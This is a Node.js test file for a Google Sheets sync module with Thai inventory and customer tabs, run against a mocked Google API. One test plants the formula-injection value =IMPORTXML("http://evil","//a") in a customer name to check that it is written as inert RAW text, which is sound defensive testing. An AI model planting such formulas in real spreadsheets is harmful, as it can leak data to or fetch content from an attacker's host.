// Sheet sync against a fake Google: signed JWT, header check before any write, RAW values, stale rows cleared.
import test from 'node:test';
import assert from 'node:assert/strict';
import { generateKeyPairSync, createVerify } from 'node:crypto';
import { openDb } from '../src/db.js';
import { seedDemo } from '../data/sample.js';
import { SheetsClient, pushAll } from '../src/sheets/gsheets.js';
import { TABS } from '../src/sheets/schema.js';

function fakeGoogle({ headers = {} } = {}) {
  const { privateKey, publicKey } = generateKeyPairSync('rsa', { modulusLength: 2048 });
  const calls = [], sheet = {};
  for (const [tab, t] of Object.entries(TABS)) sheet[tab] = [headers[tab] || t.headers, ['old row that should disappear']];
  const fetchImpl = async (url, o) => {
    calls.push({ url, method: o.method, body: o.body });
    if (url === 'https://oauth2.googleapis.com/token') {
      const jwt = new URLSearchParams(o.body).get('assertion').split('.');
      const ok = createVerify('RSA-SHA256').update(jwt[0] + '.' + jwt[1]).verify(publicKey, jwt[2], 'base64url');
      const claim = JSON.parse(Buffer.from(jwt[1], 'base64url'));
      return { ok, status: ok ? 200 : 401, json: async () => ok && claim.scope === 'https://www.googleapis.com/auth/spreadsheets' ? { access_token: 'tok', expires_in: 3600 } : { error: 'invalid_grant' } };
    }
    assert.equal(o.headers.authorization, 'Bearer tok');
    const m = /\/SHEET\/values\/([^?:]+)(:clear)?(\?valueInputOption=RAW)?$/.exec(url);
    const range = decodeURIComponent(m[1]), tab = range.slice(1, range.indexOf("'!"));
    if (o.method === 'GET') return { ok: true, status: 200, json: async () => ({ values: [sheet[tab][0]] }) };
    if (m[2]) { sheet[tab] = [sheet[tab][0]]; return { ok: true, status: 200, json: async () => ({}) }; }
    assert.ok(m[3], 'values are written RAW (no formulas from text)');
    sheet[tab] = [sheet[tab][0], ...JSON.parse(o.body).values];
    return { ok: true, status: 200, json: async () => ({}) };
  };
  const client = new SheetsClient({ key: { client_email: 'ini-sync@project.iam.gserviceaccount.com', private_key: privateKey.export({ type: 'pkcs8', format: 'pem' }) }, fetchImpl });
  return { client, calls, sheet };
}

test('push: every tab mirrored with the sheet headers; old rows removed; formulas stay text', async () => {
  const db = openDb(':memory:'); seedDemo(db);
  db.prepare("UPDATE customers SET name='=IMPORTXML(\"http://evil\",\"//a\")' WHERE id='C-0001'").run();
  const g = fakeGoogle();
  const out = await pushAll(db, g.client, 'SHEET');
  assert.equal(out.length, Object.keys(TABS).length);
  assert.equal(g.sheet['สินค้า'].length, 1 + 12);
  assert.deepEqual(g.sheet['สินค้า'].find(r => r[0] === 'LAN-0001').slice(0, 8), ['LAN-0001', 'สาย LAN Cat6 UTP (ม้วน 305 ม. ลงเป็นเมตร)', 'เมตร', 150, 730, 0, 730, 'ปกติ']);
  assert.ok(!g.sheet['ลูกค้า'].some(r => r[0] === 'old row that should disappear'));
  assert.equal(g.sheet['ลูกค้า'][1][1], '=IMPORTXML("http://evil","//a")', 'sent as RAW text — Sheets will not run it');
  assert.equal(g.sheet['ทะเบียนราคา'][1][4], 'ส่งแล้ว');
});

test('push stops before writing anything when a tab was rearranged in the sheet', async () => {
  const db = openDb(':memory:'); seedDemo(db);
  const g = fakeGoogle({ headers: { 'รับเบิก': ['วันที่', 'เลขที่เอกสาร', 'จำนวน'] } });
  await assert.rejects(pushAll(db, g.client, 'SHEET'), /หัวคอลัมน์แท็บ "รับเบิก".*ไม่ได้เขียนอะไรเลย/);
  assert.ok(g.calls.every(c => c.method !== 'PUT' && !/:clear/.test(c.url)), 'no clear or write happened');
});
